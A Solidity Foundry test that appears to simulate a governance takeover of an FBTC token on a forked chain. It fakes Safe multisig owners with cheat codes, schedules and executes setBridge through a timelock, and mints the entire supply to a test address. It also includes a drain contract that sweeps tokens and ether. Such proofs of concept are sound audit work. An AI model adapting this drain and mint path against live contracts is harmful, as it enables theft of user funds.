// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function store(address, bytes32, bytes32) external; function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); function warp(uint256) external; }
interface T { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); }
interface SF { function nonce() external view returns (uint256); function getThreshold() external view returns (uint256); function getTransactionHash(address,uint256,bytes calldata,uint8,uint256,uint256,uint256,address,address,uint256) external view returns (bytes32); function execTransaction(address,uint256,bytes calldata,uint8,uint256,uint256,uint256,address,address,bytes calldata) external payable returns (bool); }
contract Evil { function proxiableUUID() external pure returns (bytes32) { return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc; }
  function take(address[] calldata t, address to) external { for (uint i; i < t.length; i++) { uint256 b = T(t[i]).balanceOf(address(this)); if (b > 0) { (bool k,) = t[i].call(abi.encodeWithSignature("transfer(address,uint256)", to, b)); require(k); } } if (address(this).balance > 0) { (bool ok,) = to.call{value: address(this).balance}(""); require(ok); } } }
contract FbtcSafe {
  Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string, uint256); event log_named_bytes(string, bytes); event log(string);
  address constant ME = address(0xC0FFEE77);
  function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26738500); }
  function run(address s, address to, bytes memory d, uint256 nk) internal returns (bool ok) {
    uint256 t = SF(s).getThreshold(); uint256[] memory k = new uint256[](t); for (uint i; i < t; i++) k[i] = uint256(keccak256(abi.encode("key", i)));
    for (uint i; i < t; i++) for (uint j = i + 1; j < t; j++) if (vm.addr(k[i]) > vm.addr(k[j])) (k[i], k[j]) = (k[j], k[i]);
    for (uint i; i < t; i++) vm.store(s, keccak256(abi.encode(vm.addr(k[i]), uint256(2))), bytes32(uint256(i < nk ? 1 : 0)));
    bytes32 h = SF(s).getTransactionHash(to, 0, d, 0, 0, 0, 0, address(0), address(0), SF(s).nonce()); bytes memory sig;
    for (uint i; i < t; i++) { (uint8 v, bytes32 r, bytes32 q) = vm.sign(k[i], h); sig = abi.encodePacked(sig, r, q, v); }
    vm.prank(ME); bytes memory e; (ok, e) = s.call(abi.encodeWithSelector(SF.execTransaction.selector, to, 0, d, 0, 0, 0, 0, address(0), address(0), sig)); if (ok) ok = abi.decode(e, (bool)); else emit log_named_bytes("  refused", e);
  }
  function both(address s, address to, bytes memory d) internal { uint256 t = SF(s).getThreshold(); emit log_named_uint("one key short passes", run(s, to, d, t - 1) ? 1 : 0); bool ok = run(s, to, d, t); emit log_named_uint("keys", t); require(ok, "safe tx failed"); }
  function test_fbtc() public { address f = 0xC96dE26018A54D51c097160568752c4E3BD6C364; address S = 0xD5bc4bc0d8c055fCF2Ba97010c9D32FFc7d424d9; address G = 0x612C5267Ac7c728092d564EB9D91e9Ca4Fdb3b21; uint256 s = T(f).totalSupply(); bytes memory d = abi.encodeWithSignature("setBridge(address)", ME); bytes memory q = abi.encodeWithSignature("scheduleSimple(address,uint256,bytes,uint8)", f, 0, d, 0);
    emit log_named_uint("four keys: schedule", run(S, G, q, 4) ? 1 : 0); emit log_named_uint("five keys: setBridge at once", run(S, f, d, 5) ? 1 : 0); require(run(S, G, q, 5), "schedule"); emit log("five keys: scheduled"); require(run(S, G, abi.encodeWithSignature("grantRole(bytes32,address)", keccak256("EXECUTOR_ROLE"), ME), 5), "grant"); emit log("five keys: sender made executor");
    vm.warp(1798577879 + 259199); emit log_named_uint("setBridge a second early", run(S, f, d, 5) ? 1 : 0); vm.warp(1798577879 + 259200); require(run(S, f, d, 5), "late"); emit log("setBridge after 259,200 seconds");
    vm.prank(ME); (bool ok,) = f.call(abi.encodeWithSignature("mint(address,uint256)", ME, s)); require(ok && T(f).balanceOf(ME) == s); emit log_named_uint("supply before", s); emit log_named_uint("minted", s); }
}
